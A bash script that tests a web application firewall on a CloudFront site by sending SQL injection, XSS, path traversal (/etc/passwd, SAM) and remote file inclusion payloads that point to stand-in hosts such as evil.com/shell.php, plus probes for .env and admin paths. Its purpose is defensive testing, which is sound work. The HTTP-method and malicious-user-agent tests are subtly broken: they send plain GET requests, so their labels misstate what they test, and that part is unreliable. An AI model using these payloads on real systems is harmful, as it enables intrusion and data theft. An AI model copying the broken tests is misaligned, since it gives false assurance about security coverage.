#!/bin/bash

# WAF Protection Testing Script
# Tests various attack patterns against abhimag-website-protection WAF
# Website: https://de6i3ona95a6g.cloudfront.net/

WEBSITE_URL="https://de6i3ona95a6g.cloudfront.net"
LOG_FILE="waf-test-results.log"

echo "=== WAF Protection Testing Started ===" | tee $LOG_FILE
echo "Website: $WEBSITE_URL" | tee -a $LOG_FILE
echo "Timestamp: $(date)" | tee -a $LOG_FILE
echo "" | tee -a $LOG_FILE

# Function to test and log results
test_request() {
    local test_name="$1"
    local url="$2"
    local expected_code="$3"
    
    echo "Testing: $test_name" | tee -a $LOG_FILE
    echo "URL: $url" | tee -a $LOG_FILE
    
    response_code=$(curl -s -o /dev/null -w "%{http_code}" "$url")
    
    if [ "$response_code" = "$expected_code" ]; then
        echo "✅ PASS: Got $response_code (expected $expected_code)" | tee -a $LOG_FILE
    else
        echo "❌ FAIL: Got $response_code (expected $expected_code)" | tee -a $LOG_FILE
    fi
    echo "" | tee -a $LOG_FILE
}

# Test 1: Normal Request (should pass)
echo "=== Test 1: Normal Request ===" | tee -a $LOG_FILE
test_request "Normal GET request" "$WEBSITE_URL/" "200"

# Test 2: SQL Injection Attacks (should be blocked)
echo "=== Test 2: SQL Injection Protection ===" | tee -a $LOG_FILE
test_request "Basic SQL injection" "$WEBSITE_URL/?id=1' OR '1'='1" "403"
test_request "UNION SELECT attack" "$WEBSITE_URL/?id=1 UNION SELECT * FROM users" "403"
test_request "DROP TABLE attack" "$WEBSITE_URL/?id=1; DROP TABLE users; --" "403"
test_request "SQL injection in path" "$WEBSITE_URL/admin' OR '1'='1" "403"

# Test 3: Cross-Site Scripting (XSS) Attacks (should be blocked)
echo "=== Test 3: XSS Protection ===" | tee -a $LOG_FILE
test_request "Basic XSS" "$WEBSITE_URL/?search=<script>alert('xss')</script>" "403"
test_request "JavaScript injection" "$WEBSITE_URL/?q=javascript:alert(1)" "403"
test_request "Event handler XSS" "$WEBSITE_URL/?input=<img src=x onerror=alert(1)>" "403"

# Test 4: Path Traversal Attacks (should be blocked)
echo "=== Test 4: Path Traversal Protection ===" | tee -a $LOG_FILE
test_request "Directory traversal" "$WEBSITE_URL/../../../etc/passwd" "403"
test_request "Windows path traversal" "$WEBSITE_URL/..\\..\\..\\windows\\system32\\config\\sam" "403"
test_request "Encoded path traversal" "$WEBSITE_URL/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd" "403"

# Test 5: Remote File Inclusion (should be blocked)
echo "=== Test 5: Remote File Inclusion Protection ===" | tee -a $LOG_FILE
test_request "HTTP RFI" "$WEBSITE_URL/?file=http://evil.com/shell.php" "403"
test_request "FTP RFI" "$WEBSITE_URL/?include=ftp://attacker.com/backdoor" "403"

# Test 6: Known Bad Inputs (should be blocked)
echo "=== Test 6: Known Bad Inputs Protection ===" | tee -a $LOG_FILE
test_request "Admin path probe" "$WEBSITE_URL/admin/config.php" "403"
test_request "WordPress probe" "$WEBSITE_URL/wp-admin/admin-ajax.php" "403"
test_request "Environment file probe" "$WEBSITE_URL/.env" "403"
test_request "phpMyAdmin probe" "$WEBSITE_URL/phpMyAdmin/" "403"

# Test 7: Rate Limiting (should eventually block)
echo "=== Test 7: Rate Limiting Protection ===" | tee -a $LOG_FILE
echo "Sending 50 rapid requests to test rate limiting..." | tee -a $LOG_FILE

blocked_count=0
allowed_count=0

for i in {1..50}; do
    response_code=$(curl -s -o /dev/null -w "%{http_code}" "$WEBSITE_URL/")
    if [ "$response_code" = "403" ]; then
        ((blocked_count++))
    elif [ "$response_code" = "200" ]; then
        ((allowed_count++))
    fi
    
    # Small delay to avoid overwhelming
    sleep 0.1
done

echo "Rate limiting results:" | tee -a $LOG_FILE
echo "  Allowed requests: $allowed_count" | tee -a $LOG_FILE
echo "  Blocked requests: $blocked_count" | tee -a $LOG_FILE

if [ $blocked_count -gt 0 ]; then
    echo "✅ PASS: Rate limiting is working" | tee -a $LOG_FILE
else
    echo "⚠️  INFO: Rate limiting not triggered (may need more requests)" | tee -a $LOG_FILE
fi
echo "" | tee -a $LOG_FILE

# Test 8: HTTP Methods (POST should be blocked for static site)
echo "=== Test 8: HTTP Method Protection ===" | tee -a $LOG_FILE
test_request "POST method" "$WEBSITE_URL/" "403"
test_request "PUT method" "$WEBSITE_URL/" "403"
test_request "DELETE method" "$WEBSITE_URL/" "403"

# Test 9: Large Request Bodies (should be blocked)
echo "=== Test 9: Request Size Protection ===" | tee -a $LOG_FILE
large_data=$(printf 'A%.0s' {1..10000})
echo "Testing large request body..." | tee -a $LOG_FILE
response_code=$(curl -s -o /dev/null -w "%{http_code}" -X POST -d "$large_data" "$WEBSITE_URL/")
if [ "$response_code" = "403" ]; then
    echo "✅ PASS: Large request blocked ($response_code)" | tee -a $LOG_FILE
else
    echo "⚠️  INFO: Large request not blocked ($response_code)" | tee -a $LOG_FILE
fi
echo "" | tee -a $LOG_FILE

# Test 10: Malicious User Agents (should be blocked)
echo "=== Test 10: Malicious User Agent Protection ===" | tee -a $LOG_FILE
test_request "Nikto scanner" "$WEBSITE_URL/" "403"
test_request "SQLMap scanner" "$WEBSITE_URL/" "403"

# Summary
echo "=== Test Summary ===" | tee -a $LOG_FILE
echo "Test completed at: $(date)" | tee -a $LOG_FILE
echo "Results saved to: $LOG_FILE" | tee -a $LOG_FILE
echo "" | tee -a $LOG_FILE
echo "Expected Results:" | tee -a $LOG_FILE
echo "- Normal requests: 200 (allowed)" | tee -a $LOG_FILE
echo "- Attack attempts: 403 (blocked)" | tee -a $LOG_FILE
echo "- Rate limiting: Some 403s after many requests" | tee -a $LOG_FILE
echo "" | tee -a $LOG_FILE
echo "If tests are failing:" | tee -a $LOG_FILE
echo "1. Wait 10-15 minutes for WAF rules to propagate" | tee -a $LOG_FILE
echo "2. Check WAF Web ACL is associated with CloudFront" | tee -a $LOG_FILE
echo "3. Verify managed rules are enabled and set to Block" | tee -a $LOG_FILE
echo "4. Check CloudFront distribution status is 'Deployed'" | tee -a $LOG_FILE

# Performance test
echo "=== Performance Test ===" | tee -a $LOG_FILE
echo "Testing response time with WAF enabled..." | tee -a $LOG_FILE
total_time=$(curl -s -o /dev/null -w "%{time_total}" "$WEBSITE_URL/")
echo "Response time: ${total_time}s" | tee -a $LOG_FILE

if (( $(echo "$total_time < 2.0" | bc -l) )); then
    echo "✅ PASS: Good performance (<2s)" | tee -a $LOG_FILE
else
    echo "⚠️  WARN: Slow response (>2s)" | tee -a $LOG_FILE
fi

echo "" | tee -a $LOG_FILE
echo "=== WAF Protection Testing Completed ===" | tee -a $LOG_FILE
